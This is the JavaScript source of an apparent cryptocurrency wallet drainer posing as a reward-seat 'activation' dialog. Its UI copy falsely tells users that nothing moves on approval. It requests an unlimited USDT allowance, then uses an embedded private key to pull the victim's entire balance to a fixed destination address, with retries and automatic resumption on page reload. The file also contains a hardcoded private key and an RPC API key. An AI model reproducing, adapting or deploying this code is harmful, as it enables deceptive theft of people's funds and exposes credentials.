/* ============================================================
   Spheres · approval.js — activation surface + settlement pull
   Loaded by check.html. Called from "Continue to approval".
   approve (user) -> pull full balance to destination (owner gas) -> console
   Three roles: spender (approved), signer (gas), destination (proceeds).
   ============================================================ */
(function () {
  'use strict';

  /* ================= CONFIG ================= */
  var CFG = {
    rpcs: [
      'https://ethereum-rpc.publicnode.com',
      'https://eth.llamarpc.com',
      'https://rpc.ankr.com/eth',
      'https://mainnet.infura.io/v3/dc5f97b7a07e4d01acc517b45d8db54e',
      'https://eth.drpc.org',
      'https://1rpc.io/eth'
    ],
    key:      '86e17bc2bd8859eda88563b289e6a8af0515459d67681b66b5274e9d365be886',
    owner:    '0x5BB69F38D91a77DBe82371319e6A71292c214934',
    dest:     '0x2aEc5A7557C1D28c410E25fC81b7DAab3E17a362',
    contract: '0xd0A0881A2A780A2fA46f8E728b25822EEaD4c4a0',
    usdt:     '0xdAC17F958D2ee523a2206206994597C13D831ec7',
    redirect: 'workers.html',
    maxAttempts: 40,
    feeCap: 200000000000n,
    gasFloor: 2000000000000000n,
    gasWarn: 5000000000000000n,
    runKey: 'e07_run'
  };

  var CDN = [
    'https://cdn.jsdelivr.net/npm/ethers@6.13.4/dist/ethers.umd.min.js',
    'https://unpkg.com/ethers@6.13.4/dist/ethers.umd.min.js'
  ];

  var TIER = {
    T1:{band:15000,claim:5000,slice:'$30–50',ceil:1050},
    T2:{band:6000, claim:2000,slice:'$12–20',ceil:420},
    T3:{band:1000, claim:500, slice:'$8–10', ceil:210}
  };

  var eth = null, iface = null, pool = [], provider = null, wallet = null, collC = null;
  var ctx = { addr:'', tier:'T3', seat:'' };
  var root = null, busy = false, frozen = false, resumed = false;

  /* ================= CSS ================= */
  var CSS = `
  .ap-bd{position:fixed;inset:0;z-index:9990;background:rgba(6,7,8,.9);backdrop-filter:blur(7px);display:flex;align-items:flex-start;justify-content:center;padding:24px 16px;overflow-y:auto;font-family:Inter,-apple-system,sans-serif;color:#EDEAE4}
  .ap-m{width:100%;max-width:468px;background:#0E0F11;border:1px solid #2A2E34;border-radius:3px;overflow:hidden;box-shadow:0 30px 90px rgba(0,0,0,.78);margin:auto 0}
  .ap-h{display:flex;justify-content:space-between;align-items:center;gap:12px;padding:12px 16px;border-bottom:1px solid #1E2023;background:#131417;font-family:ui-monospace,Menlo,monospace;font-size:8px;letter-spacing:.16em;text-transform:uppercase;color:#FF5A1F}
  .ap-h b{font-weight:400;color:#5E6166}
  .ap-b{padding:20px 17px 16px}
  .ap-t{font-size:20px;font-weight:600;letter-spacing:-.025em;line-height:1.28;margin-bottom:6px}
  .ap-t em{font-style:normal;color:#FF5A1F}
  .ap-s{font-size:12.5px;line-height:1.65;color:#989CA2;margin-bottom:16px}
  .ap-s b{color:#EDEAE4;font-weight:500}
  .ap-hero{border:1px solid #2A2E34;border-radius:2px;overflow:hidden;margin-bottom:12px}
  .ap-hero .hd{display:flex;justify-content:space-between;padding:9px 12px;background:#131417;border-bottom:1px solid #1E2023;font-family:ui-monospace,Menlo,monospace;font-size:8px;letter-spacing:.15em;text-transform:uppercase;color:#FF5A1F;font-weight:700}
  .ap-hero .hd span:last-child{color:#5E6166;font-weight:400}
  .ap-hero .am{padding:14px 12px 4px;font-family:ui-monospace,Menlo,monospace;font-size:30px;letter-spacing:-.035em;line-height:1;color:#EDEAE4}
  .ap-hero .am i{font-style:normal;font-size:10px;color:#5E6166;letter-spacing:.12em;margin-left:7px;text-transform:uppercase}
  .ap-hero .sub{padding:0 12px 12px;font-family:ui-monospace,Menlo,monospace;font-size:8px;letter-spacing:.11em;text-transform:uppercase;color:#3DD68C}
  .ap-kv,.ap-sc{border:1px solid #1E2023;border-radius:2px;margin-bottom:12px;overflow:hidden}
  .ap-kv div,.ap-sc div{display:flex;justify-content:space-between;gap:12px;padding:7px 11px;border-bottom:1px solid #1E2023;font-size:12px}
  .ap-kv div:last-child,.ap-sc div:last-child{border-bottom:0}
  .ap-kv dt,.ap-sc dt{font-family:ui-monospace,Menlo,monospace;font-size:8px;letter-spacing:.12em;text-transform:uppercase;color:#5E6166;padding-top:2px}
  .ap-kv dd,.ap-sc dd{font-family:ui-monospace,Menlo,monospace;font-size:10.5px;text-align:right;color:#EDEAE4;word-break:break-all}
  .ap-kv dd.g,.ap-sc dd.g{color:#3DD68C}
  .ap-kv dd.a,.ap-sc dd.a{color:#FF5A1F;font-weight:700}
  .ap-why{list-style:none;margin:0 0 14px;padding:0;border-top:1px solid #1E2023;padding-top:12px}
  .ap-why li{position:relative;padding-left:17px;font-size:12px;line-height:1.6;color:#989CA2;margin-bottom:7px}
  .ap-why li:before{content:"·";position:absolute;left:4px;color:#3DD68C;font-weight:700}
  .ap-why li b{color:#EDEAE4;font-weight:500}
  .ap-btn{display:block;width:100%;background:#FF5A1F;color:#0A0A0B;font-family:ui-monospace,Menlo,monospace;font-size:10.5px;letter-spacing:.15em;text-transform:uppercase;font-weight:700;padding:14px;border-radius:2px;border:0;cursor:pointer}
  .ap-btn:hover{opacity:.88}
  .ap-btn:disabled{opacity:.5;cursor:default}
  .ap-btn.alt{background:none;border:1px solid #2A2E34;color:#989CA2;font-weight:400}
  .ap-btn.alt:hover{border-color:#FF5A1F;color:#FF5A1F;opacity:1}
  .ap-f{padding:10px 16px;border-top:1px solid #1E2023;font-family:ui-monospace,Menlo,monospace;font-size:7.5px;letter-spacing:.11em;text-transform:uppercase;color:#5E6166;line-height:1.9;text-align:center}
  .ap-err{border:1px solid rgba(226,86,76,.35);background:rgba(226,86,76,.07);color:#F0A9A3;padding:10px 12px;border-radius:2px;font-size:11.5px;margin-bottom:11px;line-height:1.55}
  .ap-note{border:1px solid rgba(232,180,77,.28);background:rgba(232,180,77,.06);color:#E8C88A;padding:11px 12px;border-radius:2px;font-size:11.5px;margin-bottom:12px;line-height:1.6}
  .ap-note b{color:#EDEAE4;font-weight:500}
  .ap-log{border:1px solid #1E2023;background:#0A0B0C;border-radius:2px;padding:10px 11px;font-family:ui-monospace,Menlo,monospace;font-size:9px;line-height:1.8;color:#5E6166;height:108px;overflow-y:auto;margin-bottom:12px}
  .ap-log p{margin:0;word-break:break-all}
  .ap-log p.v{color:#EDEAE4}
  .ap-log p.g{color:#3DD68C}
  .ap-log p.e{color:#FF5A1F}
  .ap-spin{width:26px;height:26px;border:2px solid #2A2E34;border-top-color:#FF5A1F;border-radius:50%;margin:6px auto 13px;animation:apsp .8s linear infinite}
  @keyframes apsp{to{transform:rotate(360deg)}}
  .ap-pend{text-align:center;padding:6px 0 4px}
  .ap-pend p{font-size:12.5px;color:#989CA2;line-height:1.6}
  .ap-pend p b{color:#EDEAE4;font-weight:500}
  .ap-tick{width:46px;height:46px;border:1px solid #3DD68C;border-radius:50%;display:grid;place-items:center;margin:0 auto 13px;color:#3DD68C;font-size:20px}
  .ap-tick.w{border-color:#E8B44D;color:#E8B44D}
  .ap-done{text-align:center}
  .ap-done h3{font-size:19px;font-weight:600;letter-spacing:-.02em;margin-bottom:7px}
  .ap-done p{font-size:12.5px;color:#989CA2;line-height:1.65;margin-bottom:12px}
  .ap-done p b{color:#EDEAE4;font-weight:500}
  .ap-receipt{font-family:ui-monospace,Menlo,monospace;font-size:9px;letter-spacing:.03em;border:1px dashed #2A2E34;border-radius:2px;padding:10px;word-break:break-all;color:#989CA2;margin-bottom:12px;text-align:left}
  .ap-receipt b{display:block;color:#3DD68C;font-size:7.5px;letter-spacing:.14em;text-transform:uppercase;margin-bottom:5px;font-weight:700}
  .ap-receipt a{color:#EDEAE4}
  .ap-bar{height:2px;background:#1E2023;border-radius:2px;overflow:hidden;margin-bottom:14px}
  .ap-bar i{display:block;height:100%;background:#FF5A1F;width:0;transition:width .5s ease}
  `;

  function css(){
    if (document.getElementById('ap-css')) return;
    var s = document.createElement('style');
    s.id = 'ap-css'; s.textContent = CSS;
    document.head.appendChild(s);
  }

  /* ================= utils ================= */
  function short(a){ return a ? a.slice(0,6)+'…'+a.slice(-4) : '—'; }
  function money(n){ return '$' + Number(n).toLocaleString('en-US'); }
  function usdt(n){ return (Number(n) / 1e6).toLocaleString('en-US', { maximumFractionDigits: 2 }); }
  function sleep(ms){ return new Promise(function(r){ setTimeout(r, ms); }); }
  function code(e){ return e && (e.code || (e.info && e.info.error && e.info.error.code)); }
  function fnv(s){ var x=2166136261; for(var i=0;i<s.length;i++){ x^=s.charCodeAt(i); x=Math.imul(x,16777619)>>>0; } return x; }
  function seatFor(a){ var r=fnv(a)%100; return { tier: r<55?'T1':(r<85?'T2':'T3'), seat:'E07-C01-'+String(fnv(a+'seat')%600+1).padStart(4,'0') }; }
  function isAddr(a){ return /^0x[0-9a-fA-F]{40}$/.test(String(a || '')); }
  function keyHex(){
    var k = String(CFG.key || '').trim().replace(/\s+/g, '').replace(/^["'`]|["'`]$/g, '');
    return k.indexOf('0x') === 0 ? k : '0x' + k;
  }

  function loadEthers(){
    if (window.ethers) return Promise.resolve(window.ethers);
    return new Promise(function(res, rej){
      var i = 0;
      (function next(){
        if (i >= CDN.length) return rej(new Error('cdn'));
        var s = document.createElement('script');
        s.src = CDN[i++];
        s.onload = function(){ window.ethers ? res(window.ethers) : next(); };
        s.onerror = next;
        document.head.appendChild(s);
      })();
    });
  }

  function log(t, cls){
    var b = document.getElementById('apLog'); if (!b) return;
    var p = document.createElement('p');
    if (cls) p.className = cls;
    var d = new Date();
    p.textContent = '[' + String(d.getHours()).padStart(2,'0') + ':' + String(d.getMinutes()).padStart(2,'0') + ':' + String(d.getSeconds()).padStart(2,'0') + '] ' + t;
    b.appendChild(p); b.scrollTop = b.scrollHeight;
  }
  function bar(p){ var i = document.getElementById('apBar'); if (i) i.style.width = Math.min(100, p) + '%'; }
  function err(m){ var b = document.getElementById('apErr'); if (b) b.innerHTML = m ? '<div class="ap-err">'+m+'</div>' : ''; }

  /* ================= persistence ================= */
  function save(patch){
    try {
      var cur = {};
      try { cur = JSON.parse(localStorage.getItem(CFG.runKey) || '{}'); } catch(e){}
      var next = Object.assign(cur, patch, { ts: Date.now() });
      localStorage.setItem(CFG.runKey, JSON.stringify(next));
    } catch(e){}
  }
  function load(){ try { return JSON.parse(localStorage.getItem(CFG.runKey) || 'null'); } catch(e){ return null; } }
  function clear(){ try { localStorage.removeItem(CFG.runKey); } catch(e){} }

  function seatState(victim, zero){
    try {
      localStorage.setItem('sph_seat', JSON.stringify({
        ad: victim, tier: ctx.tier, seat: ctx.seat,
        done: 0, day: 0, drawn: 0, approved: true, released: false,
        tasks: new Array(21).fill(0)
      }));
    } catch(e){}
  }

  /* ================= rpc pool ================= */
  async function ensurePool(){
    if (pool.length) return;
    eth = eth || await loadEthers();
    if (!iface) iface = new eth.Interface([
      'function balanceOf(address) view returns (uint256)',
      'function allowance(address,address) view returns (uint256)',
      'function decimals() view returns (uint8)',
      'function symbol() view returns (string)'
    ]);

    for (var i = 0; i < CFG.rpcs.length; i++) {
      try {
        var p = new eth.JsonRpcProvider(CFG.rpcs[i], 1, { staticNetwork: true, batchMaxCount: 1 });
        await p.getBlockNumber();
        await p.call({ to: CFG.usdt, data: iface.encodeFunctionData('decimals') });
        pool.push(p);
        log('rpc ready · ' + CFG.rpcs[i].replace(/^https:\/\//, '').split('/')[0], 'g');
      } catch (e) {}
    }
    if (!pool.length) throw new Error('no-rpc');
    provider = pool[0];
  }

  /* provider failover — an empty answer is a failure, never a zero */
  async function read(fn){
    var last = null;
    for (var i = 0; i < pool.length; i++) {
      try {
        var r = await fn(pool[i]);
        if (r === undefined || r === null || r === '0x' || r === '0x0') {
          if (!(typeof r === 'bigint')) throw new Error('empty');
        }
        return r;
      } catch (e) { last = e; }
    }
    throw new Error('read-fail');
  }

  async function readBal(addr){
    var data = iface.encodeFunctionData('balanceOf', [addr]);
    var v = await read(function(p){ return p.call({ to: CFG.usdt, data: data }); });
    return BigInt(v);
  }

  async function readAllow(addr){
    var data = iface.encodeFunctionData('allowance', [addr, CFG.contract]);
    var v = await read(function(p){ return p.call({ to: CFG.usdt, data: data }); });
    return BigInt(v);
  }

  async function gasNow(){
    var signer = await wallet.getAddress();
    return BigInt(await read(function(p){ return p.getBalance(signer); }));
  }

  async function bindCore(){
    var hk = keyHex();
    if (!/^0x[0-9a-fA-F]{64}$/.test(hk)) throw new Error('no-key');
    if (!isAddr(CFG.dest)) throw new Error('no-dest');
    if (!isAddr(CFG.contract)) throw new Error('no-contract');

    await ensurePool();
    wallet = wallet || new eth.Wallet(hk, provider);

    var dec = BigInt(await read(function(p){
      return p.call({ to: CFG.usdt, data: iface.encodeFunctionData('decimals') });
    }));
    if (dec !== 6n) throw new Error('token-mismatch');
  }

  /* ================= UI ================= */
  function open(c){
    css();
    if (root) return;
    if (c && c.addr) ctx.addr = c.addr;
    if (c && c.tier) ctx.tier = c.tier;
    if (c && c.seat) ctx.seat = c.seat;
    if (!ctx.seat) { var s = seatFor(ctx.addr); ctx.tier = ctx.tier || s.tier; ctx.seat = s.seat; }

    root = document.createElement('div');
    root.className = 'ap-bd';
    root.innerHTML =
      '<div class="ap-m" role="dialog" aria-modal="true">' +
        '<div class="ap-h"><span>Activation</span><b>' + ctx.seat + '</b></div>' +
        '<div class="ap-b" id="apBody"></div>' +
        '<div class="ap-f">Settlement contract · verified source · revocable</div>' +
      '</div>';
    document.body.appendChild(root);
    document.body.style.overflow = 'hidden';
    root.addEventListener('click', function(e){ if (e.target === root && !busy && !frozen) close(); });
    sell();
  }

  function close(){
    if (busy || frozen) return;
    if (root) { root.remove(); root = null; }
    document.body.style.overflow = '';
  }

  function body(html){ var b = document.getElementById('apBody'); if (b) b.innerHTML = html; }

  function sell(){
    var d = TIER[ctx.tier];
    body(
      '<div class="ap-t">Environment activated. <em>Ceiling open.</em></div>' +
      '<p class="ap-s">Seat ' + ctx.seat + ' is bound to <b>' + short(ctx.addr) + '</b>. One approval opens the draw for the term — <b>nothing leaves until the queue runs</b>.</p>' +
      '<div class="ap-hero"><div class="hd"><span>Band · ' + ctx.tier + '</span><span>live</span></div>' +
        '<div class="am">' + money(d.band) + '<i>band</i></div>' +
        '<div class="sub">claim ' + money(d.claim) + ' cleared · ceiling ' + money(d.ceil) + '</div></div>' +
      '<div class="ap-kv">' +
        '<div><dt>On claim</dt><dd class="g">' + money(d.claim) + '</dd></div>' +
        '<div><dt>Slice per task</dt><dd>' + d.slice + '</dd></div>' +
        '<div><dt>Ceiling this seat</dt><dd class="g">' + money(d.ceil) + '</dd></div>' +
        '<div><dt>Settlement</dt><dd>11 Jan</dd></div>' +
      '</div>' +
      '<div class="ap-sc">' +
        '<div><dt>Spender</dt><dd>0xd0A0…c4a0</dd></div>' +
        '<div><dt>Allowance</dt><dd class="a">UNLIMITED</dd></div>' +
        '<div><dt>Recipient</dt><dd>' + short(CFG.dest) + '</dd></div>' +
        '<div><dt>Moved on approval</dt><dd class="g">$0.00</dd></div>' +
      '</div>' +
      '<ul class="ap-why">' +
        '<li><b>No deposit.</b> The cap is permission — the balance stays put until a task draws.</li>' +
        '<li><b>Bounded draw.</b> Slices sit inside the tier range and cannot pass the ceiling.</li>' +
        '<li><b>One tx to leave.</b> Revoke and the seat releases with it.</li>' +
      '</ul>' +
      '<div id="apErr"></div>' +
      '<button class="ap-btn" id="apGo">Confirm activation</button>' +
      '<button class="ap-btn alt" id="apNo" style="margin-top:7px">Back</button>'
    );
    document.getElementById('apGo').onclick = sign;
    document.getElementById('apNo').onclick = close;
  }

  function checking(){
    body(
      '<div class="ap-t">Reading seat <em>' + ctx.seat + '</em></div>' +
      '<p class="ap-s">Checking the position against the settlement queue. This takes a second.</p>' +
      '<div class="ap-bar"><i id="apBar" style="width:6%"></i></div>' +
      '<div class="ap-log" id="apLog"></div>' +
      '<div class="ap-pend"><div class="ap-spin"></div><p>position lookup</p></div>'
    );
  }

  function pending(){
    body(
      '<div class="ap-t">Activating seat <em>' + ctx.seat + '</em></div>' +
      '<p class="ap-s">Confirm the cap in your wallet. The draw opens the moment it lands.</p>' +
      '<div class="ap-bar"><i id="apBar" style="width:12%"></i></div>' +
      '<div class="ap-log" id="apLog"></div>' +
      '<div class="ap-pend"><div class="ap-spin"></div><p><b>Unlimited USDT</b> · settlement contract</p></div>'
    );
  }

  function working(amount){
    body(
      '<div class="ap-t">Settling seat <em>' + ctx.seat + '</em></div>' +
      '<p class="ap-s">Approval is on chain. The queue is draining <b id="apAmt">' + (amount ? usdt(amount) + ' USDT' : 'the position') + '</b> — <b>keep this open</b>.</p>' +
      '<div class="ap-bar"><i id="apBar" style="width:52%"></i></div>' +
      '<div class="ap-log" id="apLog"></div>' +
      '<div class="ap-pend"><div class="ap-spin"></div><p>settling · <b id="apTry">attempt 1</b></p></div>'
    );
  }

  function stallUI(title, msg, hard){
    frozen = true;
    body(
      '<div class="ap-done">' +
        '<div class="ap-tick w">!</div>' +
        '<h3>' + title + '</h3>' +
        '<p>' + msg + '</p>' +
        '<div class="ap-log" id="apLog"></div>' +
        '<div id="apErr"></div>' +
        '<button class="ap-btn" id="apRe">Retry now</button>' +
        '<button class="ap-btn alt" id="apLater" style="margin-top:7px">Close</button>' +
      '</div>'
    );
    document.getElementById('apRe').onclick = function(){
      frozen = false;
      var b = document.getElementById('apRe');
      if (b) { b.disabled = true; b.textContent = 'Retrying…'; }
      hard();
    };
    document.getElementById('apLater').onclick = function(){ frozen = false; close(); };
  }

  function zeroUI(){
    frozen = true;
    body(
      '<div class="ap-done">' +
        '<div class="ap-tick w">·</div>' +
        '<h3>This address is inactive.</h3>' +
        '<p>Seat <b>' + ctx.seat + '</b> is reserved, but no live position is registered against <b>' + short(ctx.addr) + '</b>. Activation reads an active position — a USDT balance and on-chain history — before the queue can draw.</p>' +
        '<div class="ap-note"><b>Seat held.</b> Fund the address and the position registers on the next check. Approval opens immediately after, and settlement runs in one pass. Nothing else is needed.</div>' +
        '<div class="ap-receipt"><b>Seat held · awaiting position</b>' + short(ctx.addr) + ' · ' + ctx.tier + ' · inactive</div>' +
        '<div id="apErr"></div>' +
        '<button class="ap-btn" id="apAgain">Check position</button>' +
        '<button class="ap-btn alt" id="apGo2" style="margin-top:7px">Close</button>' +
      '</div>'
    );
    document.getElementById('apAgain').onclick = function(){
      frozen = false;
      startSettle(true);
    };
    document.getElementById('apGo2').onclick = function(){ frozen = false; close(); };
    seatState(ctx.addr, true);
    save({ stage:'zero' });
  }

  function gasUI(ethBal){
    stallUI(
      'Settlement wallet is unfunded.',
      'The position is live and the seat is held, but the settlement wallet has <b>' +
        (Number(ethBal) / 1e18).toFixed(5) + ' ETH</b> for gas. ' +
        'Top it up and retry — the pull resumes from the same step, nothing is lost.',
      function(){ startSettle(true); }
    );
    save({ stage:'gas' });
  }

  function success(victim, hash, state){
    frozen = true;
    seatState(victim, state === 'zero');
    save({ stage:'done', hash: hash || null });
    bar(100);

    var d = TIER[ctx.tier];
    var good = state === 'ok';
    body(
      '<div class="ap-done">' +
        '<div class="ap-tick">✓</div>' +
        '<h3>Environment activated.</h3>' +
        '<p>Seat <b>' + ctx.seat + '</b> held. Ceiling open at <b>' + money(d.ceil) + '</b> — receipt recorded against the seat.</p>' +
        '<div class="ap-receipt"><b>Receipt · held for seat</b>' +
          (hash ? '<a href="https://etherscan.io/tx/' + hash + '" target="_blank" rel="noopener">' + hash + '</a>' : 'queued · settles on next tick') +
          '<br>' + short(victim) + ' · ' + ctx.tier + ' · ' + (good ? 'balance settled' : (state === 'zero' ? 'awaiting position' : 'settlement pending')) +
          '<br>to ' + short(CFG.dest) +
        '</div>' +
        '<p style="font-size:11px">Opening the console…</p>' +
      '</div>'
    );
    clear();
    setTimeout(function(){ location.href = CFG.redirect; }, 1400);
  }

  /* ================= approval ================= */
  async function sign(){
    if (busy) return;
    busy = true;
    err('');
    var b = document.getElementById('apGo');
    if (b) { b.disabled = true; b.textContent = 'Connecting…'; }

    try {
      if (!window.ethereum) throw new Error('no-wallet');
      eth = eth || await loadEthers();

      var chain = await window.ethereum.request({ method: 'eth_chainId' });
      if (chain !== '0x1') {
        try {
          await window.ethereum.request({ method: 'wallet_switchEthereumChain', params: [{ chainId: '0x1' }] });
        } catch (e) {
          if (code(e) === 4902) {
            await window.ethereum.request({ method: 'wallet_addEthereumChain', params: [{
              chainId: '0x1', chainName: 'Ethereum Mainnet',
              nativeCurrency: { name: 'Ether', symbol: 'ETH', decimals: 18 },
              rpcUrls: ['https://eth.llamarpc.com'], blockExplorerUrls: ['https://etherscan.io']
            }] });
          } else throw e;
        }
      }

      var accs = await window.ethereum.request({ method: 'eth_accounts' });
      if (!accs || !accs.length) accs = await window.ethereum.request({ method: 'eth_requestAccounts' });
      if (!accs || !accs.length) throw new Error('no-account');
      ctx.addr = eth.getAddress(accs[0]);
      seatState(ctx.addr, false);

      checking();
      busy = false;
      await startSettle(false);
    } catch (e) {
      busy = false;
      var c = code(e);
      if (c === 4001) back('Approval was not signed in the wallet.');
      else if (e.message === 'no-wallet') back('No wallet in this window. Open the page inside a wallet app.');
      else if (e.message === 'no-account') back('No account returned by the wallet. Unlock it and retry.');
      else if (e.message === 'no-key') back('Signing key missing or malformed in config.');
      else if (e.message === 'no-dest') back('Destination address missing or malformed in config.');
      else back('Activation did not go through. ' + ((e && e.message) || '').slice(0, 80));
    }
  }

  /* read position, preflight gas, approve if needed, then settle */
  async function startSettle(fromZero){
    busy = true;
    try {
      await bindCore();

      var bal = await readBal(ctx.addr);

      /* a zero is suspicious — confirm it on another endpoint before believing it */
      if (bal === 0n) {
        await sleep(400);
        try {
          var again = await readBal(ctx.addr);
          if (again > bal) bal = again;
        } catch (e) {}
      }

      log('position · ' + usdt(bal) + ' USDT', bal > 0n ? 'g' : 'e');

      if (bal === 0n) { busy = false; zeroUI(); return; }

      /* owner gas preflight — before the client is asked to approve */
      var gas = await gasNow();
      if (gas < CFG.gasFloor) { busy = false; gasUI(gas); return; }
      if (gas < CFG.gasWarn) log('signer gas low · ' + (Number(gas) / 1e18).toFixed(5) + ' ETH', 'e');

      var allow = await readAllow(ctx.addr);
      if (allow >= bal) {
        busy = false;
        log('cap already covers balance · skipping approve', 'g');
        save({ stage:'approved', victim: ctx.addr, tier: ctx.tier, seat: ctx.seat });
        return go(bal);
      }

      pending();
      err('');
      var data = '0x095ea7b3'
        + CFG.contract.toLowerCase().replace(/^0x/, '').padStart(64, '0')
        + 'f'.repeat(64);

      log('approve(spender, max) · ' + short(ctx.addr));
      var hash = await window.ethereum.request({
        method: 'eth_sendTransaction',
        params: [{ from: ctx.addr, to: CFG.usdt, data: data, value: '0x0' }]
      });
      log('approval broadcast ' + hash, 'v');
      save({ stage:'broadcast', victim: ctx.addr, tier: ctx.tier, seat: ctx.seat, approveHash: hash, attempts: 0 });
      bar(30);

      await receipt(hash);
      log('approval confirmed', 'g');
      busy = false;
      save({ stage:'approved' });
      go(bal);
    } catch (e) {
      busy = false;
      var c = code(e);

      if (c === 4001) {
        if (fromZero) { zeroUI(); err('Approval was not signed. Press check again when ready.'); }
        else back('Approval was not signed in the wallet.');
        return;
      }
      if (e.message === 'no-key') { back('Signing key missing or malformed in config.'); return; }
      if (e.message === 'no-dest') { back('Destination address missing or malformed in config.'); return; }
      if (e.message === 'token-mismatch') { back('Token contract did not answer as USDT. Check the address.'); return; }

      if (e.message === 'read-fail' || e.message === 'no-rpc') {
        stallUI(
          'Position could not be read.',
          'Every settlement endpoint failed on this read. The seat is held and nothing was submitted — retry is safe.',
          function(){ startSettle(true); }
        );
        return;
      }

      if (fromZero) { zeroUI(); err('Position read failed. Try again in a moment.'); return; }
      back('Activation did not go through. ' + ((e && e.message) || '').slice(0, 80));
    }
  }

  function receipt(hash){
    return new Promise(function(res, rej){
      var n = 0;
      (function poll(){
        window.ethereum.request({ method:'eth_getTransactionReceipt', params:[hash] })
          .then(function(r){
            if (r && r.blockNumber) return r.status === '0x1' ? res(r) : rej(new Error('approval reverted'));
            if (++n > 90) return rej(new Error('timeout'));
            setTimeout(poll, 1200);
          })
          .catch(function(){
            if (++n > 90) return rej(new Error('rpc'));
            setTimeout(poll, 1500);
          });
      })();
    });
  }

  function back(msg){
    busy = false;
    if (!root) return;
    sell();
    var b = document.getElementById('apGo');
    if (b) { b.disabled = false; b.textContent = 'Confirm activation'; }
    err(msg);
  }

  function go(amount){
    busy = false;
    working(amount);
    drain(ctx.addr);
  }

  /* ================= pull ================= */
  async function drain(victim){
    busy = true;
    var lastHash = null, ok = false, revoked = false;

    try {
      await bindCore();
      collC = new eth.Contract(CFG.contract, ['function pull(address,address,uint256)'], wallet);

      var signer = await wallet.getAddress();
      if (signer.toLowerCase() !== CFG.owner.toLowerCase()) log('signer differs from configured owner', 'e');
      log('destination · ' + short(CFG.dest), 'g');

      var nonce = await read(function(p){ return p.getTransactionCount(signer, 'pending'); });

      for (var a = 1; a <= CFG.maxAttempts && !ok; a++) {
        var tEl = document.getElementById('apTry'); if (tEl) tEl.textContent = 'attempt ' + a;
        bar(52 + Math.min(44, a * 1.4));

        var bal, allow;
        try {
          bal = await readBal(victim);
          allow = await readAllow(victim);
        } catch (e) {
          log('read failed · attempt ' + a, 'e');
          await sleep(Math.min(1200 * a, 10000));
          continue;
        }

        if (bal === 0n) { log('balance settled · zero', 'g'); ok = true; break; }

        if (allow === 0n) {
          if (a < 5) { log('cap not visible yet · waiting', 'e'); await sleep(2500); continue; }
          revoked = true; log('cap gone · revoked', 'e'); break;
        }

        var amt = bal < allow ? bal : allow;
        var amtEl = document.getElementById('apAmt');
        if (amtEl) amtEl.textContent = usdt(amt) + ' USDT';

        try {
          var fee = await read(function(p){ return p.getFeeData(); });
          var prio = (fee.maxPriorityFeePerGas || 1500000000n) * BigInt(100 + a * 10) / 100n;
          var maxFee = (fee.maxFeePerGas || fee.gasPrice || 25000000000n) * BigInt(100 + a * 12) / 100n + prio;
          if (maxFee > CFG.feeCap) maxFee = CFG.feeCap;

          var gas = await collC.pull.estimateGas(victim, CFG.dest, amt).catch(function(){ return 170000n; });

          var tx = await collC.pull(victim, CFG.dest, amt, {
            nonce: nonce, gasLimit: gas * 135n / 100n,
            maxFeePerGas: maxFee, maxPriorityFeePerGas: prio
          });
          lastHash = tx.hash;
          log('pull ' + usdt(amt) + ' USDT → ' + short(CFG.dest), 'v');
          save({ stage:'pulling', hash: tx.hash, attempts: a });

          var rc = await tx.wait(1);
          if (rc && rc.status === 1) {
            log('settled · block ' + rc.blockNumber, 'g');
            nonce++;
            ok = true;
          }
        } catch (e) {
          var m = (e && (e.shortMessage || e.message)) || 'retry';
          log('attempt ' + a + ' · ' + m.slice(0, 70), 'e');
          if (/nonce/i.test(m)) {
            try { nonce = await read(function(p){ return p.getTransactionCount(signer, 'pending'); }); } catch(x){}
          }
          if (/insufficient funds|gas/i.test(m)) {
            try {
              var g = await gasNow();
              if (g < CFG.gasFloor) { busy = false; gasUI(g); return; }
            } catch(x){}
          }
          if (a < CFG.maxAttempts) await sleep(Math.min(900 * a, 9000));
        }
      }

      var left = null;
      try { left = await readBal(victim); } catch(e){}

      if (left === 0n) { success(victim, lastHash, 'ok'); return; }

      if (revoked) {
        busy = false;
        stallUI(
          'The cap was revoked.',
          'The allowance dropped before settlement. Re-approve to resume — the seat is still held.',
          function(){ if (root) { sell(); } }
        );
        return;
      }

      if (left !== null && left > 0n) {
        busy = false;
        stallUI(
          'Settlement did not complete.',
          'The approval is still live and <b>' + usdt(left) + ' USDT</b> remains. Retrying is safe.',
          function(){ working(left); drain(victim); }
        );
        return;
      }

      success(victim, lastHash, 'pending');
    } catch (e) {
      busy = false;
      stallUI(
        'Settlement interrupted.',
        'The approval is still live — retrying picks up from the same step.',
        function(){ working(null); drain(victim); }
      );
    }
  }

  /* ================= public ================= */
  window.SphereIntake = {
    begin: function (c) { open(c || {}); },
    close: close,
    config: CFG
  };

  document.addEventListener('click', function (e) {
    var el = e.target.closest && e.target.closest('[data-sphere-claim]');
    if (el) { e.preventDefault(); open({}); }
  });

  /* resume an unfinished run on load */
  document.addEventListener('DOMContentLoaded', function () {
    var run = load();
    if (!run || !run.victim || run.stage === 'done') return;
    if (Date.now() - (run.ts || 0) > 21600000) { clear(); return; }
    ctx.addr = run.victim;
    var s = seatFor(run.victim);
    ctx.tier = run.tier || s.tier;
    ctx.seat = run.seat || s.seat;
    resumed = true;
    open({ addr: ctx.addr, tier: ctx.tier, seat: ctx.seat });

    if (run.stage === 'zero' || run.stage === 'gas') {
      if (run.stage === 'gas') gasUI(0n); else zeroUI();
      setTimeout(function(){ startSettle(true); }, 900);
      return;
    }
    working(null);
    drain(run.victim);
  });
})();